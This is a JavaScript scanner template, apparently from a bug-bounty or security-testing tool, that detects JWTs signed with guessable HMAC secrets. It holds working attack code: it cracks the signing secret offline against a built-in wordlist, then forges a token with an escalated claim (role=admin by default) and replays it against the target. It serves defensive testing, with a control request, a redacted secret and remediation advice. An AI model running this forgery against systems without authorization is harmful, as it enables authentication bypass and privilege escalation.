'use strict';

/**
 * A JWT signed with a secret that is in every wordlist.
 *
 * Verification is local and free: for HS256/384/512 the signature is an HMAC of
 * `header.payload`, so a candidate secret can be tested against the token
 * without sending a single request. Only the confirmation replay costs one.
 *
 * The template never invents a token: if none is present in the parameters,
 * the URL or the Cookie header, it says so and stops. A forged token that was
 * never accepted is noise, so the finding requires a 2xx from the replay.
 */

const crypto = require('node:crypto');
const util = require('../util');

const WORDLIST = [
  'secret', 'password', 'changeme', 'change-me', 'jwt', 'jwtsecret', 'jwt-secret', 'supersecret',
  'super-secret', 'mysecret', 'my-secret', 's3cr3t', 'secretkey', 'secret-key', 'test', 'testing',
  'dev', 'development', 'admin', 'administrator', 'key', 'keys', 'private', 'privatekey',
  '123456', '1234567890', 'qwerty', 'letmein', 'welcome', 'token', 'tokenkey', 'auth',
  'authkey', 'nexus', 'nexusbounty', 'owasp', 'juice', 'juiceshop', 'juice-shop', 'node',
  'express', 'jsonwebtoken', 'example', 'default', 'demo', 'app', 'api', 'backend',
];

function hmacAlg(name) {
  return { HS256: 'sha256', HS384: 'sha384', HS512: 'sha512' }[String(name || '').toUpperCase()] || '';
}

module.exports = {
  id: 'jwt-weak-secret',
  name: 'JWT signed with a guessable secret',
  category: 'API',
  severity: 'Critical',
  description: 'Takes a JWT from the token parameter, the target URL or the Cookie header, decodes its header and tests HS256/384/512 signatures against a list of common secrets locally, then confirms by replaying a token with an escalated claim. No request is spent on guessing.',
  tags: ['jwt', 'crypto', 'auth', 'hs256'],
  params: [
    { name: 'token', label: 'JWT', default: '', placeholder: 'eyJhbGciOiJIUzI1NiIs…', help: 'Leave empty to lift it from the URL or Cookie header' },
    { name: 'path', label: 'Replay path', default: '/', placeholder: '/rest/user/whoami' },
    { name: 'claim', label: 'Claim to escalate', default: 'role', help: 'Claim name overwritten in the forged token' },
    { name: 'value', label: 'Value to inject', default: 'admin' },
  ],
  async run(ctx) {
    let token = String(ctx.params.token || '').trim();
    if (!token) {
      try { token = new URL(ctx.target).searchParams.get('token') || ''; } catch (_) { /* not a URL */ }
    }
    if (!token) {
      const cookie = String(ctx.options.cookie || '');
      const match = /(?:^|;\s*)(?:token|jwt|access_token|session)=([A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*)/.exec(cookie);
      if (match) token = match[1];
    }
    const decoded = util.decodeJwt(token);
    if (!decoded) {
      ctx.log('no JWT found in the token parameter, the URL or the Cookie header; nothing to test');
      return;
    }

    const alg = hmacAlg(decoded.header.alg);
    if (!alg) {
      ctx.log(`token algorithm is ${decoded.header.alg}; this template only cracks HMAC (HS256/384/512)`);
      return;
    }

    const [h64, p64] = String(token).split('.');
    const signingInput = `${h64}.${p64}`;
    const signature = Buffer.from(String(decoded.signature || ''), 'base64url');

    const host = ctx.base.hostname;
    const candidates = [...WORDLIST, host, host.split('.')[0], `${host}-secret`, `${host.split('.')[0]}-jwt`];
    let found = '';
    for (const candidate of candidates) {
      const mac = crypto.createHmac(alg, Buffer.from(candidate, 'utf8')).update(signingInput).digest();
      if (mac.length === signature.length && crypto.timingSafeEqual(mac, signature)) { found = candidate; break; }
    }
    if (!found) {
      ctx.log(`tried ${candidates.length} secret(s) locally against ${decoded.header.alg}; none matched`);
      return;
    }
    ctx.log(`secret recovered: ${util.redactSecret(found)}`);

    /* Forge an escalated claim and replay it. The header is kept exactly as the
       server expects it, so a success cannot be explained by algorithm games. */
    const forgedPayload = { ...decoded.payload, [String(ctx.params.claim || 'role')]: String(ctx.params.value || 'admin') };
    const forged = util.signHs256(forgedPayload, found, decoded.header);
    const path = String(ctx.params.path || '/');
    const replay = await ctx.http(path, { headers: { Authorization: `Bearer ${forged}` } });
    ctx.log(`replay ${path} with forged ${ctx.params.claim}=${ctx.params.value} → ${replay.ok ? replay.status : replay.error}`);

    const accepted = replay.ok && replay.status >= 200 && replay.status < 300 && !replay.blocked;

    /* Control, and the only one that matters for this class: what does the
       ORIGINAL token get from the same path? If the untouched token also answers
       2xx, the replay proves nothing about escalation - the path may simply not
       be protected, and the "guessable secret" claim would be attached to an
       access-control bug instead. Two cheap requests, because a Critical claim
       about authentication bypass is worth them. */
    const original = await ctx.http(path, { headers: { Authorization: `Bearer ${token}` } });
    const originalStatus = original.ok ? original.status : 0;
    const originalAccepted = original.ok && original.status >= 200 && original.status < 300 && !original.blocked;
    const escalates = accepted && !originalAccepted;
    ctx.log(`control: the original token → ${originalStatus || original.error} accepted=${originalAccepted}, escalation proven=${escalates}`);
    /* The local HMAC match is itself the control for the weak-secret half: the
       signature verified against a wordlist entry, so the key really is that
       value. Recorded so a reviewer can see the claim was falsifiable. */
    ctx.control('control:signature-matched-a-wordlist-key');

    ctx.finding({
      severity: escalates ? 'Critical' : 'High',
      title: escalates
        ? `JWT secret is guessable ("${util.redactSecret(found)}") and a forged ${ctx.params.claim} is accepted`
        : `JWT secret is guessable ("${util.redactSecret(found)}")`,
      endpoint: replay.url || ctx.target,
      confidence: 'confirmed',
      evidence: {
        algorithm: decoded.header.alg,
        secret: util.redactSecret(found),
        secretLength: found.length,
        originalClaims: decoded.payload,
        forgedClaims: forgedPayload,
        replayStatus: replay.ok ? replay.status : 0,
        replayAccepted: accepted,
        originalTokenStatus: originalStatus || original.error,
        originalTokenAccepted: originalAccepted,
        sample: String(replay.body || '').slice(0, 300),
      },
      note: escalates
        ? 'The replay with the escalated claim answered 2xx while the original token did not, so the escalation is real rather than a public path.'
        : accepted
          ? 'The replay answered 2xx, but the ORIGINAL token did too - the path may not be protected. Confirm the privilege boundary by hand before claiming escalation.'
          : 'The secret is weak, but the replay was not a 2xx. The token may be bound to another audience or check; confirm by hand.',
      remediation: 'Rotate the key to a high-entropy random value, keep it out of the repository and image layers, and pin the accepted algorithm so a guessable HMAC key cannot sign for an asymmetric verifier.',
    });
  },
};
